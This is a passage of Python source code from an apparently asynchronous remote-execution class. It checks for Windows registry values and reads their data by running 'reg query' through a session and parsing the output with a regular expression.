        stdout, _, rc = await self._exec(
            session,
            f'reg query "{reg_key}" /v "{value_name}" 2>nul',
        )
        return rc == 0 and value_name.lower() in stdout.lower()

    async def _read_value(
        self, session: Any, reg_key: str, value_name: str
    ) -> str:
        """Read and return the data for a specific registry value."""
        stdout, _, rc = await self._exec(
            session,
            f'reg query "{reg_key}" /v "{value_name}" 2>nul',
        )
        if rc != 0 or not stdout:
            return ""
        # Parse reg query output: <ValueName>    REG_SZ    <data>
        match = re.search(
            rf"{re.escape(value_name)}\s+REG_\w+\s+(.+)",
            stdout,
            re.IGNORECASE,
        )
        return match.group(1).strip() if match else ""
